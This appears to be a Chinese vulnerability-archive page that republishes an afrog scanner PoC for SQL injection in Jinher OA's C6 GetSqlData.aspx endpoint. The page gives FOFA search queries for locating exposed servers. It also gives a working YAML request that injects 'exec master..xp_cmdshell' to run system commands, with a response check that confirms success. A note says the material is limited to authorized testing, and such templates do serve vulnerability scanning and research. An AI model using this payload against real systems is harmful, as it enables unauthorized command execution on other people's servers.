---
title: 'jinher-c6-getsqldata-sqli: 金和 OA C6-GetSqlData.aspx SQL注入'
cve: ''
severity: 高危
type: ''
vendor: 金和
product: 金和OA C6-GetSqlData.aspx
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinher-c6-getsqldata-sqli.yaml
biupoc_url: https://poc.biu.life/ti/E4j5f85-aXxktf1wxLV622pSnIGZXDhDqOM9A4pPaxw-G12z8aBc3CAtg-mSOJbGzzX6QfFMvOyUlVj_f7_El6B5o978X_7BQUAN_zA-DBEsK958KTcS
references:
- http://www.yxfzedu.com/article/3343
- https://github.com/AboSteam/POPC/blob/main/%E6%9F%90%E5%92%8COA%20C6-GetSqlData.aspx%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_33608000/article/details/136715288
- https://blog.csdn.net/qq_36334672/article/details/135977110
---

# jinher-c6-getsqldata-sqli: 金和 OA C6-GetSqlData.aspx SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/E4j5f85-aXxktf1wxLV622pSnIGZXDhDqOM9A4pPaxw-G12z8aBc3CAtg-mSOJbGzzX6QfFMvOyUlVj_f7_El6B5o978X_7BQUAN_zA-DBEsK958KTcS) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：金和OA C6-GetSqlData.aspx
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="金和网络-金和OA"fofa: body="src=\"/c6/WebResource.axd"

## PoC

```yaml
id: jinher-c6-getsqldata-sqli

info:
  name: 金和 OA C6-GetSqlData.aspx SQL注入
  author: zan8in
  severity: high
  description: |-
    fofa: app="金和网络-金和OA" 
    fofa: body="src=\"/c6/WebResource.axd"
  tags: jinher,sqli
  created: 2023/09/03

rules:
  r0:
    request:
      method: POST
      path: /C6/Control/GetSqlData.aspx/.ashx
      headers:
        Content-Type: text/plain
      body: |
        exec master..xp_cmdshell 'ipconfig'
    expression: response.status == 200 && response.body.bcontains(b'Windows IP')
expression: r0()
```

独立文件：[`pocs/2025/2025_jinher-c6-getsqldata-sqli-金和-oa-c6-getsqldata-aspx-sql注入.yaml`](../../pocs/2025/2025_jinher-c6-getsqldata-sqli-金和-oa-c6-getsqldata-aspx-sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinher-c6-getsqldata-sqli.yaml
- http://www.yxfzedu.com/article/3343
- https://github.com/AboSteam/POPC/blob/main/%E6%9F%90%E5%92%8COA%20C6-GetSqlData.aspx%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_33608000/article/details/136715288
- https://blog.csdn.net/qq_36334672/article/details/135977110
